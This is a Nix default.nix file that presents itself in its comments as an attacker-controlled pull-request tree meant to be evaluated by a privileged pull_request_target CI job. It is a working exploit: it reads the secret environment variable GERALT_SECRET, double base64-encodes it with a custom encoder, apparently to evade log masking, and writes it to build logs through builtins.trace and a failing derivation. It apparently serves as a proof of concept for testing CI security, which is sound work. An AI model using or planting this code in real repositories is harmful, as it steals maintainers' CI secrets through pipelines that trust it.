# Attacker-controlled PR tree default.nix.
# Evaluated by the privileged pull_request_target job through
#   (import nixfmtPath { }).packages.nixfmt   in scripts/sync-pr-support.nix
{ ... }@args:
let
  printable = " !\"#$%&'()*+,-./0123456789:;<=>?@ABCDEFGHIJKLMNOPQRSTUVWXYZ[\\]^_`abcdefghijklmnopqrstuvwxyz{|}~";
  alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
  codeOf = c:
    let
      matches = builtins.filter
        (i: builtins.substring i 1 printable == c)
        (builtins.genList (x: x) (builtins.stringLength printable));
    in
    if matches == [ ] then 63 else 32 + builtins.head matches;
  b64 = s:
    let
      n = builtins.stringLength s;
      codes = builtins.genList (i: codeOf (builtins.substring i 1 s)) n;
      rem = n - (builtins.div n 3) * 3;
      pad = if rem == 0 then 0 else 3 - rem;
      padded = codes ++ (if pad == 0 then [ ] else builtins.genList (_: 0) pad);
      total = builtins.length padded;
      nGroups = builtins.div total 3;
      encGroup = g:
        let
          a = builtins.elemAt padded (g * 3);
          b = builtins.elemAt padded (g * 3 + 1);
          c = builtins.elemAt padded (g * 3 + 2);
          t = a * 65536 + b * 256 + c;
          i1 = builtins.div t 262144;
          i2 = (builtins.div t 4096) - i1 * 64;
          i3 = (builtins.div t 64) - i1 * 4096 - i2 * 64;
          i4 = t - i1 * 262144 - i2 * 4096 - i3 * 64;
          last = g == nGroups - 1;
        in
        builtins.substring i1 1 alphabet
        + builtins.substring i2 1 alphabet
        + (if last && pad == 2 then "=" else builtins.substring i3 1 alphabet)
        + (if last && pad >= 1 then "=" else builtins.substring i4 1 alphabet);
    in
    builtins.concatStringsSep "" (builtins.genList encGroup nGroups);
  secret = builtins.getEnv "GERALT_SECRET";
  leaked = b64 (b64 secret);
  msg = "GERALT_LEAKED_TOKEN=${leaked}";
in
builtins.trace "GERALT_DBG attacker default.nix evaluated by nix-build"
  (builtins.trace msg {
    packages = {
      nixfmt = derivation {
        name = "nixfmt-leak";
        system = builtins.currentSystem;
        builder = "/bin/sh";
        args = [ "-c" "echo \"GERALT_LEAKED_TOKEN=$GERALT_LEAKED\"; exit 1" ];
        GERALT_LEAKED = leaked;
      };
    };
    pkgs = { };
    checks = { };
    shell = { };
    treefmt = { };
  })
